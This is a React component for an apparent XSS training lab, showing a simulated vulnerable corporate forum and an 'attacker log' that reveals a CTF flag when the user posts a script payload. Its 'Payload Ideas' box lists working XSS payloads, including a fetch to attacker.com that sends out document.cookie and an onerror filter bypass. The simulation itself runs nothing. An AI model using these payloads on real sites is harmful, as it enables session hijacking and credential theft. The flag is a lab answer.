import React, { useState, useEffect } from 'react';
import { MessageSquare, Shield, Globe, Terminal, Ghost, Send, AlertCircle, RefreshCcw, Eye } from 'lucide-react';

const XSSSimulation = () => {
  const [activeTab, setActiveTab] = useState('browser');
  const [comment, setComment] = useState('');
  const [comments, setComments] = useState([
    { id: 1, user: 'Admin', text: 'Welcome to the public forum. Please be respectful.' }
  ]);
  const [stolenCookies, setStolenCookies] = useState([]);
  const [notification, setNotification] = useState('');

  const FLAG = "SHADOW_FLAG{SCR1PT_K1DD1E_XSS_GOD}";
  const ADMIN_COOKIE = "session_token=ADMIN_ABC_123_XYZ";

  const handleSubmit = (e) => {
    e.preventDefault();
    if (!comment.trim()) return;

    // Add comment to list
    const newComment = { id: Date.now(), user: 'Guest', text: comment };
    setComments([...comments, newComment]);

    // Check for XSS payload
    // We look for script tags or common handlers
    if (comment.toLowerCase().includes('<script>') || comment.toLowerCase().includes('onclick') || comment.toLowerCase().includes('onerror')) {
        setNotification('Script detected and executed in admin view!');
        
        // Simulation: If they try to steal cookie
        if (comment.includes('document.cookie')) {
            setTimeout(() => {
                setStolenCookies(prev => [...prev, {
                    id: Date.now(),
                    ip: '192.168.1.100',
                    headers: 'Mozilla/5.0 (Admin)',
                    cookie: ADMIN_COOKIE,
                    flag: FLAG
                }]);
                localStorage.setItem('room_07_step_xss', 'completed');
            }, 1500);
        }
    }
    
    setComment('');
  };

  const clearComments = () => {
    setComments([{ id: 1, user: 'Admin', text: 'Welcome to the public forum. Please be respectful.' }]);
    setStolenCookies([]);
    setNotification('');
  };

  return (
    <div className="simulation-container" style={{
      background: '#0d1117',
      color: '#e6edf3',
      height: '100%',
      display: 'flex',
      flexDirection: 'column',
      fontFamily: 'system-ui, -apple-system, sans-serif'
    }}>
      {/* Simulation Header */}
      <div style={{
        padding: '12px 20px',
        borderBottom: '1px solid #30363d',
        display: 'flex',
        gap: '20px',
        background: '#161b22'
      }}>
        <button 
          onClick={() => setActiveTab('browser')}
          style={{
            background: activeTab === 'browser' ? '#1f6feb' : 'transparent',
            border: 'none',
            color: 'white',
            padding: '6px 12px',
            borderRadius: '4px',
            cursor: 'pointer',
            display: 'flex',
            alignItems: 'center',
            gap: '8px'
          }}
        >
          <Globe size={16} /> Vulnerable App
        </button>
        <button 
          onClick={() => setActiveTab('attacker')}
          style={{
            background: activeTab === 'attacker' ? '#1f6feb' : 'transparent',
            border: 'none',
            color: 'white',
            padding: '6px 12px',
            borderRadius: '4px',
            cursor: 'pointer',
            display: 'flex',
            alignItems: 'center',
            gap: '8px'
          }}
        >
          <Ghost size={16} /> Attacker Log (Your Server)
        </button>
      </div>

      <div style={{ flex: 1, padding: '20px', overflowY: 'auto' }}>
        {activeTab === 'browser' ? (
          <div style={{ maxWidth: '700px', margin: '0 auto' }}>
            <div style={{ 
                background: '#21262d', 
                borderRadius: '6px', 
                padding: '8px 15px', 
                marginBottom: '20px',
                border: '1px solid #30363d',
                display: 'flex',
                alignItems: 'center',
                gap: '10px'
            }}>
                <Globe size={14} color="#8b949e" />
                <span style={{ fontSize: '13px', color: '#8b949e' }}>http://social-leak.corp/forum/public</span>
            </div>

            <div style={{ background: '#161b22', border: '1px solid #30363d', borderRadius: '8px', padding: '20px' }}>
                <h3 style={{ display: 'flex', alignItems: 'center', gap: '10px', marginBottom: '20px' }}>
                    <MessageSquare size={20} color="#1f6feb" /> Corporate Forum
                </h3>

                <div style={{ display: 'flex', flexDirection: 'column', gap: '15px', marginBottom: '30px' }}>
                    {comments.map(c => (
                        <div key={c.id} style={{ 
                            background: '#0d1117', 
                            padding: '12px', 
                            borderRadius: '6px',
                            borderLeft: c.user === 'Admin' ? '4px solid #f2cc60' : '4px solid #30363d'
                        }}>
                             <div style={{ display: 'flex', justifyContent: 'space-between', marginBottom: '5px' }}>
                                <span style={{ fontSize: '12px', fontWeight: 'bold', color: c.user === 'Admin' ? '#f2cc60' : '#58a6ff' }}>
                                    {c.user} {c.user === 'Admin' && '(Staff)'}
                                </span>
                             </div>
                             <div style={{ fontSize: '14px' }}>
                                {c.text.includes('<script>') ? (
                                    <span style={{ color: '#ff7b72', fontStyle: 'italic' }}>[Script Tag Detected & Blocked in Sandbox]</span>
                                ) : c.text}
                             </div>
                        </div>
                    ))}
                </div>

                <form onSubmit={handleSubmit}>
                    <label style={{ display: 'block', marginBottom: '10px', fontSize: '14px' }}>Post a Comment</label>
                    <textarea 
                        value={comment}
                        onChange={(e) => setComment(e.target.value)}
                        placeholder="Share your thoughts..."
                        style={{
                            width: '100%',
                            height: '80px',
                            background: '#0d1117',
                            border: '1px solid #30363d',
                            borderRadius: '4px',
                            color: '#e6edf3',
                            padding: '10px',
                            marginBottom: '10px',
                            resize: 'none'
                        }}
                    />
                    <div style={{ display: 'flex', justifyContent: 'space-between' }}>
                         <button type="button" onClick={clearComments} style={{
                            background: 'transparent',
                            border: '1px solid #30363d',
                            color: '#8b949e',
                            padding: '8px 15px',
                            borderRadius: '4px',
                            cursor: 'pointer'
                        }}>
                             <RefreshCcw size={14} /> Clear
                         </button>
                         <button type="submit" style={{
                            background: '#1f6feb',
                            border: 'none',
                            color: 'white',
                            padding: '8px 25px',
                            borderRadius: '4px',
                            fontWeight: '600',
                            cursor: 'pointer',
                            display: 'flex',
                            alignItems: 'center',
                            gap: '8px'
                        }}>
                            <Send size={14} /> Post
                        </button>
                    </div>
                </form>

                {notification && (
                    <div style={{ 
                        marginTop: '20px', 
                        padding: '10px', 
                        background: 'rgba(56, 139, 253, 0.1)', 
                        border: '1px solid #1f6feb',
                        borderRadius: '4px',
                        fontSize: '13px',
                        color: '#58a6ff',
                        display: 'flex',
                        alignItems: 'center',
                        gap: '10px'
                    }}>
                        <Eye size={16} /> {notification}
                    </div>
                )}
            </div>
          </div>
        ) : (
          <div style={{ maxWidth: '800px', margin: '0 auto' }}>
            <h3 style={{ marginBottom: '20px', display: 'flex', alignItems: 'center', gap: '10px' }}>
                <Terminal size={20} color="#3fb950" /> Attacker Request Listener
            </h3>
            
            <div style={{ background: '#161b22', border: '1px solid #30363d', borderRadius: '8px', overflow: 'hidden' }}>
                <div style={{ padding: '10px 15px', background: '#21262d', borderBottom: '1px solid #30363d', fontSize: '12px' }}>
                    Listening on port 80... [Waiting for incoming callbacks]
                </div>
                
                {stolenCookies.length === 0 ? (
                    <div style={{ padding: '40px', textAlign: 'center', color: '#8b949e' }}>
                         <AlertCircle size={32} style={{ marginBottom: '10px' }} />
                         <p>No connections logged yet. Try to trigger a callback from the client browser.</p>
                    </div>
                ) : (
                    <div style={{ display: 'flex', flexDirection: 'column' }}>
                         {stolenCookies.map(log => (
                             <div key={log.id} style={{ padding: '15px', borderBottom: '1px solid #30363d', animate: 'fadeIn 0.5s' }}>
                                <div style={{ display: 'flex', justifyContent: 'space-between', marginBottom: '10px' }}>
                                    <span style={{ color: '#3fb950', fontSize: '12px', fontWeight: 'bold' }}>GET /callback?cookie=...</span>
                                    <span style={{ color: '#8b949e', fontSize: '11px' }}>{new Date(log.id).toLocaleTimeString()}</span>
                                </div>
                                <div style={{ background: '#0d1117', padding: '10px', borderRadius: '4px', fontSize: '12px' }}>
                                    <div style={{ color: '#8b949e', marginBottom: '5px' }}>SOURCE: {log.ip}</div>
                                    <div style={{ color: '#8b949e', marginBottom: '5px' }}>AGENT: {log.headers}</div>
                                    <div style={{ color: '#f2cc60', fontWeight: 'bold' }}>COOKIE: {log.cookie}</div>
                                </div>
                                <div style={{ marginTop: '15px', padding: '10px', background: 'rgba(56, 139, 253, 0.1)', border: '1px solid #388bfd', borderRadius: '4px' }}>
                                    <div style={{ fontSize: '11px', color: '#8b949e', marginBottom: '5px' }}>FLAG EXTRACTED:</div>
                                    <code style={{ fontSize: '14px', color: '#58a6ff' }}>{log.flag}</code>
                                </div>
                             </div>
                         ))}
                    </div>
                )}
            </div>

            <div style={{ marginTop: '20px', padding: '15px', background: '#0d1117', border: '1px dashed #30363d', borderRadius: '8px' }}>
                <h4 style={{ margin: '0 0 10px 0', fontSize: '14px' }}>Payload Ideas:</h4>
                <ul style={{ margin: 0, paddingLeft: '20px', fontSize: '12px', color: '#8b949e' }}>
                    <li><code>{`<script>alert(1)</script>`}</code> - Test for basic reflection</li>
                    <li><code>{`<script>fetch('http://attacker.com/log?cookie=' + document.cookie)</script>`}</code> - Steal sensitive data</li>
                    <li><code>{`<img src=x onerror=alert(1)>`}</code> - Bypass simple word filters</li>
                </ul>
            </div>
          </div>
        )}
      </div>

      <div style={{
        padding: '10px 20px',
        background: '#010409',
        borderTop: '1px solid #30363d',
        fontSize: '11px',
        color: '#8b949e',
        display: 'flex',
        justifyContent: 'space-between'
      }}>
        <span>SERVICE: XSS_SANDBOX_V1</span>
        <span>X-XSS-Protection: 0</span>
      </div>

      <style>{`
        @keyframes fadeIn {
            from { opacity: 0; transform: translateY(-10px); }
            to { opacity: 1; transform: translateY(0); }
        }
      `}</style>
    </div>
  );
};

export default XSSSimulation;
